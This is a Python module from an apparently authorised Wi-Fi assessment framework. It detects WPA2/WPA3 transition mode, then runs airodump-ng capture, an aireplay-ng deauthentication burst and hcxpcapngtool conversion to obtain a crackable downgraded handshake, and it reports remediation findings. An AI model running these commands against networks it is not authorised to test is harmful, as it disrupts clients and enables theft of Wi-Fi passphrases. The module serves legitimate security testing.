"""WPA3 and transition-mode assessment.

WPA3-SAE has no offline passphrase attack, but a network that runs WPA2 and
WPA3 side by side (transition mode) can still be pushed back to WPA2: a
deauthentication forces the client to associate with the WPA2 half, and the
4-way handshake is then crackable offline. This module detects which case an AP
is in, captures the downgraded handshake when it is a transition network, and
says so plainly when it is SAE-only.
"""

from __future__ import annotations

import time
from typing import List

from ..findings import Finding
from ..runner import Command, Result
from .base import ModuleContext, TargetModule


def classify(encryption: str) -> str:
    """Return 'sae-only', 'transition', 'wpa2' or 'unknown' for a cipher string."""
    value = (encryption or "").lower()
    if "transition" in value:
        return "transition"
    sae = "sae" in value or "wpa3" in value
    wpa2 = "wpa2" in value or ("wpa" in value and "wpa3" not in value) or "psk" in value
    if sae and wpa2:
        return "transition"
    if sae:
        return "sae-only"
    if wpa2:
        return "wpa2"
    return "unknown"


class Wpa3Module(TargetModule):
    name = "wpa3"
    description = "WPA3/transition-mode check: downgrade to WPA2 and capture the handshake"
    feature = "wpa3"
    requires = ("airodump-ng", "aireplay-ng", "hcxpcapngtool")

    def plan(self, ctx: ModuleContext) -> List[Command]:
        target = ctx.target
        assert target is not None
        kind = classify(target.encryption)
        ctx.wpa3_kind = kind  # type: ignore[attr-defined]
        if kind == "sae-only":
            ctx.log("wpa3: SAE-only network - no offline downgrade path, reporting only")
            return []
        stamp = time.strftime("%Y%m%d-%H%M%S")
        prefix = ctx.path(f"wpa3-{target.bssid.replace(':', '')}-{stamp}")
        hashes = ctx.path(f"wpa3-{target.bssid.replace(':', '')}-{stamp}.22000")
        deauth = int(min(ctx.config.limit("deauth_count"), 32))
        channel = str(target.channel or "1")
        ctx.wpa3_hashes = hashes  # type: ignore[attr-defined]
        return [
            Command(
                ["airodump-ng", "-c", channel, "--bssid", target.bssid, "-w", str(prefix), ctx.config.interface],
                timeout=ctx.config.limit("capture_seconds"),
                note=f"capture on channel {channel} while forcing a WPA2 association",
            ),
            Command(
                ["aireplay-ng", "--deauth", str(deauth), "-a", target.bssid, ctx.config.interface],
                timeout=30,
                note=f"bounded deauth ({deauth} frames) to force WPA2 association",
            ),
            Command(
                ["hcxpcapngtool", "-o", str(hashes), str(prefix) + "-01.cap"],
                timeout=120,
                note="convert the downgraded handshake to hashcat 22000",
            ),
        ]

    def interpret(self, ctx: ModuleContext, results: List[Result]) -> List[Finding]:
        if ctx.config.dry_run:
            return []
        kind = getattr(ctx, "wpa3_kind", "unknown")
        target = ctx.target.bssid if ctx.target else ""
        if kind == "sae-only":
            return [
                Finding(
                    severity="info",
                    title="WPA3-SAE only: no offline passphrase attack",
                    detail=(
                        "This AP advertises WPA3-SAE without a WPA2 fallback, so captured frames "
                        "cannot be cracked offline. Keep WPA3 and 802.11w enabled; protect against "
                        "online guessing with long passphrases."
                    ),
                    target=target,
                    evidence="encryption: SAE",
                )
            ]
        if kind == "wpa2":
            return [
                Finding(
                    severity="low",
                    title="WPA2 only: no WPA3 downgrade to test",
                    detail="The AP does not advertise WPA3, so transition-mode downgrade does not apply.",
                    target=target,
                )
            ]
        findings = [
            Finding(
                severity="high",
                title="Transition mode allows a WPA2 downgrade",
                detail=(
                    "The AP advertises WPA2 and WPA3 together. A client can be forced back to "
                    "WPA2, where the 4-way handshake is crackable offline. Move to WPA3-only with "
                    "PMF (802.11w) required, or isolate WPA2 clients on a separate SSID."
                ),
                target=target,
                evidence="encryption: WPA2+WPA3 transition",
            )
        ]
        hashes = getattr(ctx, "wpa3_hashes", None)
        if hashes is not None and hashes.exists() and hashes.read_text(encoding="utf-8", errors="replace").strip():
            ctx.register_capture("wpa3-hashes", hashes)
            findings.append(
                Finding(
                    severity="critical",
                    title="Downgraded WPA2 handshake captured",
                    detail="The forced WPA2 association produced a hashcat 22000 hash; the PSK can now be tested offline.",
                    target=target,
                    evidence=str(hashes),
                )
            )
        return findings
